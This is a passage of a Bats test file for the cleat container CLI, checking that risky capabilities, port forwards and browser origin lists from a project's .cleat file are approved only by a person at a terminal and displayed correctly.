  printf '[caps]\ngit\neven-more-dangerous\n[box.dev.resources]\nmemory = 6g\n' > "$p/.cleat"
  _person
  _term_size() { printf '30 80'; }
  _BOX=dev
  run resolve_caps "$p" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "    Box dev"
  refute_output --partial "Deletes"
  unset _BOX
  _CFG_DONE=""
  run cmd_trust --show "$p"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "    Box dev"
  refute_output --partial "Deletes"
}

@test "round H: cleat trust --show prints the three kinds in full, the hosts folded under the first" {
  local p="$TEST_TEMP/h10" i
  mkdir -p "$p"
  { printf "$_H_FILE"; for i in 1 2 3 4 5; do printf 'origin = site%s.example.com\n' "$i"; done; } > "$p/.cleat"
  _person
  _term_size() { printf '30 80'; }
  run cmd_trust --show "$p"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "    Ports           3000, 5173, on localhost while a session runs"
  assert_line "    Browser         the box may open only docs.example.com, site1.example.com,"
  assert_line "                                          site2.example.com,"
  assert_line "                                          site3.example.com,"
  assert_line "                                          site4.example.com, site5.example.com"
  assert_line "                                          in your browser"
  assert_line "    Deletes         $(_cap_description even-more-dangerous)"
  # The line that names the project prints its path, which is under TMPDIR
  # and wider than 78 on a Mac. It is not what this holds.
  run awk 'length($0) > 78' <<< "$(sed $'s/\033\\[[0-9;]*m//g' <<< "$output" | grep -v -F -e "$p" -e "$(cd "$p" && pwd -P)")"
  assert_output ""
}

# QL-8: a kind enters the canonical form with its round. A project whose
# approved .cleat already lists one of the three is asked once more now that
# it counts. From the files of the tree at the base of round H (a809bb9):
# its approval of this file wrote the copy and the setup hash below, byte
# for byte (the rm capability, [ports] and [browser] dropped by its writer).
@test "round H: a project approved by the tree before round H is asked once about the three kinds (QL-8)" {
  local p="$TEST_TEMP/ql8"
  mkdir -p "$p"
  printf '[caps]\ngit\nunsafe-rm\n[ports]\n3000\n[browser]\norigin = docs.example.com\n[setup]\necho hi\n' > "$p/.cleat"
  _cfg_dir "$p"
  mkdir -p "$_CFG_D"
  printf '[caps]\ngit\n[setup]\necho hi\n' > "$_CFG_D/config"
  cp "$p/.cleat" "$_CFG_D/raw"
  printf 'd28b1973427f736bce1d09e6babe5ec8\n' > "$_CFG_D/setup"
  printf '%s\n' "$p" > "$_CFG_D/path"
  _cfg_folder_id "$p/." > "$_CFG_D/ino"
  printf '\n' >> "$_CFG_D/ino"
  # The setup hash is the one this tree builds: the framing is frozen.
  _cfg_payloads "$p/.cleat" "$p"
  run printf '%s' "$_CFG_PL_H"
  assert_output "d28b1973427f736bce1d09e6babe5ec8"
  _person
  _term_size() { printf '30 80'; }
  run resolve_caps "$p" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  # The three rows and no other: git and the setup were approved before.
  assert_line --index 0 "  ▸ This project's .cleat changed since you approved it"
  assert_line --index 1 "    Ports           3000, on localhost while a session runs"
  assert_line --index 2 "    Browser         the box may open only docs.example.com in your browser"
  assert_line --index 3 "    Deletes         $(_cap_description even-more-dangerous)"
  assert_line --index 4 "    Until you say yes, the box keeps the .cleat you approved."
  assert_output --partial "Kept the approved .cleat. The changes stay in the file."
  # Asked once: the no is remembered.
  _CFG_DONE=""
  run resolve_caps "$p" <<< "y"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output "  ▸ .cleat has changes you declined. Review them: cleat trust"
  run cap_is_active git
}

# QL-8 from the files of the released CLI: v1.6.0 trusted the file (its view
# stripped unsafe-rm and it read neither [ports] nor [browser]). The upgrade
# carries none of the three, the next start asks about them once.
@test "upgrade: a project trusted by v1.6.0 that lists the three kinds is asked once about them (QL-8)" {
  _up_setup
  local p="$TEST_TEMP/ql8r"
  mkdir -p "$p"
  printf '[caps]\ngit\nunsafe-rm\n[ports]\n3000\n[browser]\norigin = docs.example.com\n' > "$p/.cleat"
  _v160 trust "$p"
  run grep -c "$p" "$CLEAT_TRUST_FILE"
  assert_output "1"
  _person
  _term_size() { printf '30 80'; }
  run resolve_caps "$p" <<< "y"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "  ▸ This project's .cleat changed since you approved it"
  refute_output --partial "Host access"
  assert_line "    Ports           3000, on localhost while a session runs"
  assert_line "    Deletes         $(_cap_description even-more-dangerous)"
  _CFG_DONE=""
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run cap_is_active even-more-dangerous
  assert_success
  run printf '%s' "$_CFG_PORTS"
  assert_output "3000"
}

# The launch summary has no row for ports: the forwards do not exist when it
# prints (B-42).
@test "round H: the launch summary has no row for the ports of the approved copy" {
  _CFG_PORTS="3000"
  ACTIVE_CAPS=(git)
  run _print_summary_block "cleat-test-main"
  refute_output --partial "Ports"
  refute_output --partial "3000"
  _CFG_PORTS=""
}

# B-41 and section 2 of the rulings: the ports of the approved copy open at a
# session of a person through the forward of cleat open (here a stand-in by
# port), each in a subshell, all under one bound of time. One line for each
# forward that came up, with its address. One amber line names every port
# that did not. Ctrl-C is ignored meanwhile and the trap of the caller comes
# back after. A second call for the same box opens nothing.
_h_forward_standin() {
  _open_forward() {                      # <box> <box port> <host port> <no browser>
    printf '%s %s %s\n' "$1" "$2" "$4" >> "$TEST_TEMP/fw.calls"
    case "$2" in
      3000)
        # Ctrl-C at the cleat that waits for the forwards: ignored there.
        kill -INT $$ 2>/dev/null
        printf 'http://localhost:3000\n' ;;
      3001) printf 'Port 3001 is taken on this machine. Using 3002.\nhttp://localhost:3002\n' ;;
      4000) _open_say error "No session runs in box \"main\"."; exit 1 ;;
      5000) local n=0; while [ "$n" -lt 300 ]; do sleep 0.1; n=$(( n + 1 )); done; printf 'http://localhost:5000\n' ;;
    esac
    return 0
  }
}

@test "round H: the ports open at a session of a person, one line each and one amber line for all that did not" {
  local t0 t1
  _h_forward_standin
  _RESOLVED_PROJECT="$TEST_TEMP/proj"
  _CFG_PORTS="$(printf '3000\n3001\n4000\n5000')"
  _CFG_PORTS_SECS=2
  _CFG_PORTS_DONE=""
  _is_interactive() { return 0; }
  _is_tty() { return 1; }
  trap 'echo held' INT
  t0=$SECONDS
  _cfg_open_ports main > "$TEST_TEMP/fw.out" 2>&1
  t1=$SECONDS
  local held
  held="$(trap -p INT)"
  trap - INT
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/fw.out"
  assert_output "$(printf '  ▸ Forwarded port 3000 to http://localhost:3000 for this session\n  ▸ Forwarded port 3001 to http://localhost:3002 for this session\n  ! Ports 4000, 5000 of .cleat were not forwarded. cleat open <port> says why.')"
  # One bound for all of them: the hanging forward is told to end.
  run test $(( t1 - t0 )) -le 5
  assert_success
  run cat "$TEST_TEMP/fw.calls"
  assert_output "$(printf 'main 3000 1\nmain 3001 1\nmain 4000 1\nmain 5000 1')"
  # Ctrl-C at the waiting cleat was ignored (the stand-in of port 3000
  # sends one, no line says held) and the caller's trap is back.
  run printf '%s' "$held"
  assert_output "trap -- 'echo held' SIGINT"
  # One port alone that does not come up names itself.
  _CFG_PORTS="4000"
  _CFG_PORTS_DONE=""
  run _cfg_open_ports main
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output "  ! Port 4000 of .cleat was not forwarded. cleat open 4000 says why."
}

@test "round H: no port opens off a terminal, without ports or a second time for the same box" {
  _h_forward_standin
  _RESOLVED_PROJECT="$TEST_TEMP/proj"
  _CFG_PORTS="3000"
  _CFG_PORTS_DONE=""
  _is_tty() { return 1; }
  _is_interactive() { return 1; }
  run _cfg_open_ports main
  assert_failure
  assert_output ""
  _is_interactive() { return 0; }
  _CFG_PORTS=""
  run _cfg_open_ports main
  assert_failure
  _CFG_PORTS="3000"
  _cfg_open_ports main > /dev/null
  # The reopen after a live account switch: nothing twice.
  run _cfg_open_ports main
  assert_failure
  assert_output ""
  run cat "$TEST_TEMP/fw.calls"
  assert_output "main 3000 1"
}

# The forwards are the session's: the box of the project the session runs,
# whatever folder the person typed cleat in.
@test "round H: the forward of a port of the copy targets the session's project" {
  mkdir -p "$TEST_TEMP/sessproj"
  _OPEN_FOR_PROJECT="$TEST_TEMP/sessproj"
  _open_target main
  run printf '%s' "$_OPEN_CNAME"
  assert_output "$(container_name_for "$TEST_TEMP/sessproj" main)"
  _OPEN_FOR_PROJECT=""
}

# A box section of ports the file drops where the box gets the same by the
# bare one: the note of a dropped section that changes nothing, never a row
# (T4 with the kinds of round H, _cfg_box_view_mem).
@test "round H: a dropped ports section that changes nothing for its box says so under the box" {
  local p="$TEST_TEMP/h11"
  mkdir -p "$p"
  printf '[caps]\ngit\n[ports]\n3000\n[box.main.ports]\n3000\n' > "$p/.cleat"
  _h_person_yes "$p"
  printf '[caps]\ngit\n[ports]\n3000\n' > "$p/.cleat"
  _person
  _term_size() { printf '30 80'; }
  run resolve_caps "$p" <<< "n"
  assert_output ""
  run cmd_trust "$p" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "    Box main"
  assert_line "    Own section removed. What it gets stays the same."
  refute_output --partial "Ports"
}

# Round F (F11): the line that counts a box's ports and the one that counts
# the browser origins fold as the kit folds: a long box name made the first
# 97 columns at a terminal of 80.
@test "round F: the count lines of ports and origins fold inside the window" {
  local p="$TEST_TEMP/fwide" i row sec="box.abcdefghijklmnopqrstuvwxyz01234.ports"
  mkdir -p "$p"
  {
    printf '[caps]\ngit\n[%s]\n' "$sec"
    for i in $(seq 1001 1120); do printf '%s\n' "$i"; done
    printf '[browser]\n'
    for i in $(seq 1 40); do printf 'origin = https://h%s.example.com\n' "$i"; done
  } > "$p/.cleat"
  _is_tty() { return 0; }
  _term_size() { printf '30 80'; }
  run _warn_project_h_lines "$p/.cleat" "$p/.cleat" "$sec"$'\nbrowser\n'
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 0 --partial "  ! [$sec] in .cleat names 120 ports."
  assert_output --partial "[browser] in .cleat names 40 origins."
  while IFS= read -r row; do
    run test "${#row}" -lt 80
    assert_success
  done <<< "$output"
}

# Round F (F4): cleat trust --show prints under the approved title what is in
# force: an rm switch, a port or a browser host of the copy that the record
# of a person's yes does not hold waits and is shown under the waiting lines.
@test "round F: trust --show lists the copy's rm switch, ports and hosts without a person's record as waiting" {
  local p="$TEST_TEMP/f4show" all
  mkdir -p "$p"
  printf "$_H_FILE" > "$p/.cleat"
  _h_person_yes "$p"
  _cfg_dir "$p"
  rm -f "$_CFG_D/person"
  _is_interactive() { return 1; }
  _is_tty() { return 1; }
  run cmd_trust --show "$p"
  all="$(sed $'s/\033\\[[0-9;]*m//g' <<< "$output")"
  run sed -n '/The approved .cleat of/,/Waiting in .cleat, not applied/p' <<< "$all"
  assert_line "    git"
  refute_output --partial "even-more-dangerous"
  refute_output --partial "3000"
  refute_output --partial "docs.example.com"
  run sed -n '/Waiting in .cleat, not applied/,$p' <<< "$all"
  assert_output --partial "even-more-dangerous"
  assert_output --partial "3000"
  assert_output --partial "docs.example.com"
  # With the record the three stand under the approved title.
  _h_person_yes "$p"
  run cmd_trust --show "$p"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "even-more-dangerous"
  refute_output --partial "Waiting in .cleat, not applied"
}

# Round F (F6): a file that drops a box's own caps section, so the box then
# reads a bare section with the rm switch, asks at a start of that box with
# the Deletes row, as a drop that adds ssh asks. A yes gives the box the
# switch, a no keeps it off.
@test "round F: a dropped box caps section that would give the rm switch asks with the Deletes row" {
  local p="$TEST_TEMP/f6" ans
  for ans in y n; do
    rm -rf "$p" "$CLEAT_CONFIG_DIR/approved"
    mkdir -p "$p"
    printf '[caps]\ngit\neven-more-dangerous\n[box.dev.caps]\ngit\n' > "$p/.cleat"
    _h_person_yes "$p"
    printf '[caps]\ngit\neven-more-dangerous\n' > "$p/.cleat"
    _is_interactive() { return 0; }
    _is_tty() { return 0; }
    _term_size() { printf '40 80'; }
    _BOX=dev
    _CFG_DONE=""
    _CFG_COPY_SEEN=""
    run resolve_caps "$p" <<< "$ans"
    run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
    assert_output --partial "This project's .cleat changed since you approved it"
    assert_line "    Box dev"
    assert_line "    Deletes         No prompt on risky rm or Chrome actions"
    _CFG_DONE=""
    _CFG_COPY_SEEN=""
    _is_interactive() { return 1; }
    _is_tty() { return 1; }
    resolve_caps "$p" < /dev/null > /dev/null 2>&1
    if [[ "$ans" == y ]]; then
      run cap_is_active even-more-dangerous
      assert_success
    else
      run cap_is_active even-more-dangerous
      assert_failure
    fi
  done
}

# Round F (F7): a forward of a port of the copy ended past the bound while it
# held the locks of cleat open (its trap deferred by a long exec of the box)
# lets them go once it is gone. A subshell records its owner as the session's
# process, so they read as live for a minute and every cleat open on the
# machine was refused that long. A lock of another process stays.
@test "round F: a forward of the copy ended past the bound leaves no lock of cleat open" {
  local fw
  # The forward wants a docker client on PATH before its probe: the stub's,
  # never whatever the host has or lacks (a WSL2 runner has none).
  use_docker_stub
  CLEAT_RUN_DIR="$TEST_TEMP/run"
  mkdir -p "$CLEAT_RUN_DIR"
  _RESOLVED_PROJECT="$TEST_TEMP/proj"
  mkdir -p "$_RESOLVED_PROJECT"
  _open_box_up() { _open_target "$1"; _OPEN_I_CAGED=plain; _OPEN_I_ID=abc; _OPEN_I_STARTED=x; }
  _box_has_attached_session() { return 0; }
  _open_host_python() { echo /usr/bin/python3; }
  _open_self() { echo "$BATS_TEST_FILENAME"; }
  # The box holds the probe's exec: the trap of the forward never runs
  # before the KILL, as when bash defers it behind a foreground command.
  _open_interrupted() { :; }
  _open_probe() {
    local n=0
    : > "$TEST_TEMP/probe.started"
    while [ "$n" -lt 100 ]; do sleep 0.1; n=$(( n + 1 )); done
    return 0
  }
  _CFG_PORTS="3000"
  _CFG_PORTS_SECS=1
  _CFG_PORTS_DONE=""
  _is_interactive() { return 0; }
  _is_tty() { return 1; }
  _cfg_open_ports main > "$TEST_TEMP/o" 2>&1
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/o"
  assert_output "  ! Port 3000 of .cleat was not forwarded. cleat open 3000 says why."
  run test -e "$TEST_TEMP/probe.started"
  assert_success
  fw="$CLEAT_RUN_DIR/$(container_name_for "$_RESOLVED_PROJECT" main)/forwards"
  run test -e "$fw/.lock"
  assert_failure
  run test -e "$CLEAT_RUN_DIR/.open/.lock"
  assert_failure
  # A lock another process holds is never let go.
  mkdir -p "$CLEAT_RUN_DIR/.open/.lock"
  printf 'pid 1 at 5\n' > "$CLEAT_RUN_DIR/.open/.lock/owner"
  _cfg_ports_let_go main 99999999
  run test -d "$CLEAT_RUN_DIR/.open/.lock"
  assert_success
}

# X3 (d) of the closing round: a forward of the copy killed past the bound
# leaves its probe running (the pipeline is a child of the forward), which
# wrote .probe.<pid> and its .out into the box's forwards folder late. The
# real _open_probe runs, its exec stood in by a box that answers late.
@test "closing round: a forward of the copy killed past the bound leaves no probe file in the forwards folder" {
  local fw n=0
  # The forward wants a docker client on PATH before its probe: the stub's,
  # never whatever the host has or lacks (a WSL2 runner has none).
  use_docker_stub
  CLEAT_RUN_DIR="$TEST_TEMP/run"
  mkdir -p "$CLEAT_RUN_DIR"
  _RESOLVED_PROJECT="$TEST_TEMP/proj"
  mkdir -p "$_RESOLVED_PROJECT"
  _open_box_up() { _open_target "$1"; _OPEN_I_CAGED=plain; _OPEN_I_ID=abc; _OPEN_I_STARTED=x; }
  _box_has_attached_session() { return 0; }
  _open_host_python() { echo /usr/bin/python3; }
  _open_self() { echo "$BATS_TEST_FILENAME"; }
  _open_interrupted() { :; }
  _open_probe_run() {
    local k=0
    : > "$TEST_TEMP/probe.started"
    while [ "$k" -lt 40 ]; do sleep 0.1; k=$(( k + 1 )); done
    printf 'ok\nend\n'
    printf '0\n' > "$2" 2>/dev/null
    : > "$TEST_TEMP/probe.done"
  }
  _CFG_PORTS="3000"
  _CFG_PORTS_SECS=1
  _CFG_PORTS_DONE=""
  _is_interactive() { return 0; }
  _is_tty() { return 1; }
  _cfg_open_ports main > "$TEST_TEMP/o" 2>&1
  run test -e "$TEST_TEMP/probe.started"
  assert_success
  # The orphaned probe ends on its own: polled under a bound.
  while [ ! -e "$TEST_TEMP/probe.done" ] && [ "$n" -lt 150 ]; do sleep 0.1; n=$(( n + 1 )); done
  run test -e "$TEST_TEMP/probe.done"
  assert_success
  fw="$CLEAT_RUN_DIR/$(container_name_for "$_RESOLVED_PROJECT" main)/forwards"
  run ls -A "$fw"
  refute_output --partial ".probe"
}

# Round F (F8): the ports of a caged box print once, after their forward
# lines, the line cleat open prints for a caged box, in the same words. The
# forward stands in by the real _open_show of cleat open.
@test "round F: the ports of a caged box print the cage line of cleat open once" {
  _open_forward() {
    _open_show "$1" "$2" "$2" "" "${_F8_CAGE:-plain}" 1 new
    return 0
  }
  _RESOLVED_PROJECT="$TEST_TEMP/proj"
  _CFG_PORTS="$(printf '3000\n3001')"
  _is_interactive() { return 0; }
  _is_tty() { return 1; }
  _F8_CAGE=caged
  _CFG_PORTS_DONE=""
  run _cfg_open_ports main
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output "$(printf '  ▸ Forwarded port 3000 to http://localhost:3000 for this session\n  ▸ Forwarded port 3001 to http://localhost:3001 for this session\n  ! Box "main" is caged. Its page runs in your browser, outside the cage.')"
  _F8_CAGE=plain
  _CFG_PORTS_DONE=""
  run _cfg_open_ports main
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  refute_output --partial "caged"
}

# Round F, fix 1 (B1 of the check): the project switch never approves a
# change of class P that would give a box the rm switch. A file that drops
# a box's own caps section (or renames it, or keeps only another kind of
# it) leaves that box the bare one with the switch: under
# CLEAT_TRUST_PROJECT=1 the change is not applied off a terminal and asked
# about with the Deletes row at one. A start of main under the switch does
# not approve it for the box either.
@test "round F: the project switch does not approve a dropped box caps section that gives the rm switch" {
  local p="$TEST_TEMP/f6t" new
  for new in '[caps]\ngit\neven-more-dangerous\n' \
    '[caps]\ngit\neven-more-dangerous\n[box.DEV.caps]\ngit\n' \
    '[caps]\ngit\neven-more-dangerous\n[box.dev.env]\nX=1\n'; do
    rm -rf "$p" "$CLEAT_CONFIG_DIR/approved"
    mkdir -p "$p"
    printf '[caps]\ngit\neven-more-dangerous\n[box.dev.caps]\ngit\n' > "$p/.cleat"
    _h_person_yes "$p"
    printf "$new" > "$p/.cleat"
    export CLEAT_TRUST_PROJECT=1
    # Off a terminal: not applied, the line names the switch.
    _is_interactive() { return 1; }
    _is_tty() { return 1; }
    _BOX=dev
    _CFG_DONE=""
    _CFG_COPY_SEEN=""
    run resolve_caps "$p" < /dev/null
    run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
    assert_output --partial "Not applied from .cleat, no terminal to ask: even-more-dangerous"
    run cap_is_active even-more-dangerous
    assert_failure
    # A start of main approves nothing for dev either.
    _BOX=main
    _CFG_DONE=""
    _CFG_COPY_SEEN=""
    resolve_caps "$p" < /dev/null > /dev/null 2>&1
    # At a terminal it asks with the Deletes row and a no keeps it off.
    _is_interactive() { return 0; }
    _is_tty() { return 0; }
    _term_size() { printf '40 80'; }
    _BOX=dev
    _CFG_DONE=""
    _CFG_COPY_SEEN=""
    run resolve_caps "$p" <<< "n"
    run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
    assert_line "    Box dev"
    assert_line "    Deletes         No prompt on risky rm or Chrome actions"
    unset CLEAT_TRUST_PROJECT
    _is_interactive() { return 1; }
    _is_tty() { return 1; }
    _CFG_DONE=""
    _CFG_COPY_SEEN=""
    resolve_caps "$p" < /dev/null > /dev/null 2>&1
    run cap_is_active even-more-dangerous
    assert_failure
  done
}

@test "round F: cleat trust --yes off a terminal does not approve a dropped box caps section that gives the rm switch" {
  local p="$TEST_TEMP/f6y" new tv
  for new in '[caps]\ngit\neven-more-dangerous\n' \
    '[caps]\ngit\neven-more-dangerous\n[box.DEV.caps]\ngit\n'; do
    for tv in 0 1; do
      rm -rf "$p" "$CLEAT_CONFIG_DIR/approved"
      mkdir -p "$p"
      printf '[caps]\ngit\neven-more-dangerous\n[box.dev.caps]\ngit\n' > "$p/.cleat"
      _h_person_yes "$p"
      printf "$new" > "$p/.cleat"
      unset CLEAT_TRUST_PROJECT
      [[ "$tv" != 1 ]] || export CLEAT_TRUST_PROJECT=1
      _is_interactive() { return 1; }
      _is_tty() { return 1; }
      _BOX=""
      _CFG_DONE=""
      _CFG_COPY_SEEN=""
      run cmd_trust --yes "$p" < /dev/null
      assert_failure
      run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
      assert_output --partial "Not approved without a person at a terminal: even-more-dangerous"
      refute_output --partial "Trusted"
      unset CLEAT_TRUST_PROJECT
      _BOX=dev
      _CFG_DONE=""
      _CFG_COPY_SEEN=""
      ACTIVE_CAPS=()
      resolve_caps "$p" < /dev/null > /dev/null 2>&1
      run cap_is_active even-more-dangerous
      assert_failure
    done
  done
  # A change of class P that leaves the rm switch where it was is approved.
  rm -rf "$p" "$CLEAT_CONFIG_DIR/approved"
  mkdir -p "$p"
  printf '[caps]\ngit\neven-more-dangerous\n[box.dev.caps]\ngit\n' > "$p/.cleat"
  _h_person_yes "$p"
  printf '[caps]\ngit\neven-more-dangerous\n[box.dev.caps]\ngit\nssh\n' > "$p/.cleat"
  _BOX=""
  _CFG_DONE=""
  _CFG_COPY_SEEN=""
  run cmd_trust --yes "$p" < /dev/null
  assert_success
  assert_output --partial "Trusted"
}

# X3 (a) of the closing round: the line off a terminal names each kind once,
# in one word a kind. A copy whose box dev holds the rm switch, approved by
# a person: a file that renames the section to box qa moves the switch, as
# a change of the whole file and of the box. The line said
# "even-more-dangerous, the rm switch".
@test "closing round: the line of cleat trust --yes off a terminal names each kind once in one word" {
  local p="$TEST_TEMP/x3a"
  mkdir -p "$p"
  printf '[caps]\ngit\n[box.dev.caps]\ngit\neven-more-dangerous\n[ports]\n3000\n' > "$p/.cleat"
  _h_person_yes "$p"
  printf '[caps]\ngit\n[box.qa.caps]\ngit\neven-more-dangerous\n[ports]\n3001\n' > "$p/.cleat"
  _is_interactive() { return 1; }
  _is_tty() { return 1; }
  _BOX=""
  _CFG_DONE=""
  _CFG_COPY_SEEN=""
  run cmd_trust --yes "$p" < /dev/null
  assert_failure
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "  ! Not approved without a person at a terminal: even-more-dangerous, ports"
  refute_output --partial "the rm switch"
  # A file that takes the switch away names it by the same word.
  rm -rf "$p" "$CLEAT_CONFIG_DIR/approved"
  mkdir -p "$p"
  printf '[caps]\ngit\neven-more-dangerous\n' > "$p/.cleat"
  _h_person_yes "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  _CFG_DONE=""
  _CFG_COPY_SEEN=""
  run cmd_trust --yes "$p" < /dev/null
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "  ! Not approved without a person at a terminal: even-more-dangerous"
}

# ── Round B of v1.7.1: a project's [browser] in four states ─────────────────
# R1, R3 and R4 of the lead's rulings (rulings.md section 22): the grammar,
# the canonical form, only a person approves it, every change is asked
# about, the rows of the one question. The bridge itself and its table of
# decisions are held in browser_bridge.bats, the summary row in
# terminal_ux.bats.

# The rows of the question of a start of <project> at a person's terminal
# of 30x80, answered <answer>, colours taken out.
_rb_ask() {                              # <project> <answer>
  _person
  _term_size() { printf '30 80'; }
  _CFG_DONE=""
  _CFG_COPY_SEEN=""
  run resolve_caps "$1" <<< "$2"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
}

# The state resolve_caps leaves in this process off a terminal.
_rb_state() {                            # <project>
  _is_interactive() { return 1; }
  _is_tty() { return 1; }
  _CFG_DONE=""
  _CFG_COPY_SEEN=""
  resolve_caps "$1" < /dev/null > /dev/null 2>&1
  printf '%s|%s' "$_CFG_BROWSER_STATE" "$_CFG_BROWSER_HOSTS"
}

@test "round B: the canonical form of the four states" {
  local p="$TEST_TEMP/rbc" f want
  mkdir -p "$p"
  while IFS='|' read -r f want; do
    printf "$f" > "$p/.cleat"
    run _canon_of "$p"
    assert_output "$(printf "$want")"
  done <<'ROWS'
[caps]\ngit\n|[caps]\ngit
[caps]\ngit\n[browser]\n|[caps]\ngit
[caps]\ngit\n[browser]\nallow = safe\n|[caps]\ngit
[caps]\ngit\n[browser]\nallow = Safe\n# a comment\n\n|[caps]\ngit
[caps]\ngit\n[browser]\nallow = yes\n|[caps]\ngit\n[browser]\nallow = yes
[caps]\ngit\n[browser]\nAllow = yes\n|[caps]\ngit
[caps]\ngit\n[browser]\nallow = NO\n|[caps]\ngit\n[browser]\nallow = no
[caps]\ngit\n[browser]\norigin = b.example.com\norigin = a.example.com\n|[caps]\ngit\n[browser]\nallow = only\norigin = a.example.com\norigin = b.example.com
[caps]\ngit\n[browser]\nallow = yes\norigin = a.example.com\n|[caps]\ngit\n[browser]\nallow = only\norigin = a.example.com
[caps]\ngit\n[browser]\nallow = safe\norigin = a.example.com\n|[caps]\ngit\n[browser]\nallow = only\norigin = a.example.com
[caps]\ngit\n[browser]\nallow = no\norigin = a.example.com\n|[caps]\ngit\n[browser]\nallow = no
[caps]\ngit\n[browser]\nallow = maybe\n|[caps]\ngit
[caps]\ngit\n[browser]\nallow = yes\nallow = no\n|[caps]\ngit
[caps]\ngit\n[browser]\nallow = yes\nallow = YES\n|[caps]\ngit\n[browser]\nallow = yes
[caps]\ngit\n[browser]\norigin = localhost\norigin = host.docker.internal\n|[caps]\ngit\n[browser]\nallow = only
[caps]\ngit\n[browser]\nallow = yes\norigin = localhost:3000\n|[caps]\ngit\n[browser]\nallow = only
[caps]\ngit\n[browser]\nallow = safe\norigin = localhost:3000\n|[caps]\ngit\n[browser]\nallow = only
[caps]\ngit\n[browser]\nallow = no\norigin = localhost:3000\n|[caps]\ngit\n[browser]\nallow = no
[caps]\ngit\n[browser]\nallow = only\n|[caps]\ngit\n[browser]\nallow = only
[caps]\ngit\n[browser]\nallow = ONLY\n|[caps]\ngit\n[browser]\nallow = only
[caps]\ngit\n[browser]\nallow = Only\norigin = b.example.com\norigin = a.example.com\n|[caps]\ngit\n[browser]\nallow = only\norigin = a.example.com\norigin = b.example.com
[caps]\ngit\n[box.dev.browser]\nallow = yes\n|[caps]\ngit
ROWS
}

# A list wins over yes and safe though the parser kept none of its hosts:
# every one refused, or past the 64 values it reads. It is then a list of
# Anthropic's own hosts alone. Its row, the summary, config --list and
# cleat browser origins say so.
@test "round B: a list whose every host is dropped is a list of Anthropic's own alone" {
  local p="$TEST_TEMP/rbe" i
  mkdir -p "$p"
  {
    printf '[caps]\ngit\n[browser]\nallow = yes\n'
    for i in $(seq 1 64); do printf 'origin = not a host %s\n' "$i"; done
    printf 'origin = docs.example.com\n'
  } > "$p/.cleat"
  run _canon_of "$p"
  assert_output "$(printf '[caps]\ngit\n[browser]\nallow = only')"
  printf '[caps]\ngit\n[browser]\nallow = yes\norigin = localhost:3000\n' > "$p/.cleat"
  _rb_ask "$p" y
  assert_line "    Browser         the box may open only Anthropic's sign-in hosts"
  refute_line "                    browser"
  refute_output --partial "any page"
  run _rb_state "$p"
  assert_output "list|"
  _CFG_BROWSER_STATE=list
  _CFG_BROWSER_HOSTS=""
  unset CLEAT_BROWSER_BRIDGE
  run _browser_summary_project_row
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output "  Browser:    only Anthropic's sign-in hosts (from .cleat)"
  run _config_list_browser "$p"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "    only Anthropic's sign-in hosts"
  _cleat_caller_dir() { printf '%s' "$p"; }
  run _browser_origins_print
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "  This project's .cleat holds a list with no host kept. Its boxes"
  assert_line "  open only Anthropic's sign-in hosts:"
  assert_line "    platform.claude.com"
  refute_output --partial "localhost"
  # The bridge under it: Anthropic's own, nothing of the built-in list.
  local _BRIDGE_STATE=list _BRIDGE_HOSTS=""
  run _bridge_origins_effective
  assert_line "platform.claude.com"
  refute_line "github.com"
  refute_line ""
}

# The word only is the mark of a list in any case of its letters, as yes,
# no and safe are (round T of v1.7.1). Alone it is a list of Anthropic's
# sign-in hosts. It names no odd word and the copy keeps it lower case.
@test "round T: allow = only is read in any case of its letters, with and without origin lines" {
  local p="$TEST_TEMP/rto" w
  mkdir -p "$p"
  for w in Only ONLY oNlY only; do
    printf '[caps]\ngit\n[browser]\nallow = %s\n' "$w" > "$p/.cleat"
    _cfg_browser_of "allow = $w"
    run printf '%s|%s|%s' "$_CFG_BR_STATE" "$_CFG_BR_BADWORD" "$_CFG_BR_CANON"
    assert_output "list||allow = only"
    _rb_ask "$p" y
    assert_line "    Browser         the box may open only Anthropic's sign-in hosts"
    refute_output --partial "Ignoring a value of allow"
    run _rb_state "$p"
    assert_output "list|"
    printf '[caps]\ngit\n[browser]\nallow = %s\norigin = docs.example.com\n' "$w" > "$p/.cleat"
    _cfg_browser_of "allow = $w"$'\n'"origin = docs.example.com"
    run printf '%s|%s|%s' "$_CFG_BR_STATE" "$_CFG_BR_BADWORD" "$_CFG_BR_CANON"
    assert_output "list||allow = only"$'\n'"origin = docs.example.com"
    _rb_ask "$p" y
    assert_line --partial "the box may open only docs.example.com in your browser"
    refute_output --partial "Ignoring a value of allow"
    run _rb_state "$p"
    assert_output "list|docs.example.com"
  done
}

# Hostile values of the box: each reads as the rule says, never as yes by
# accident.
@test "round B: hostile values of [browser] read as the rule says" {
  local p="$TEST_TEMP/rbh"
  mkdir -p "$p"
  # A tab or a blank around the word is spacing. A carriage return at the
  # end of a line is CRLF. One inside the word is another word.
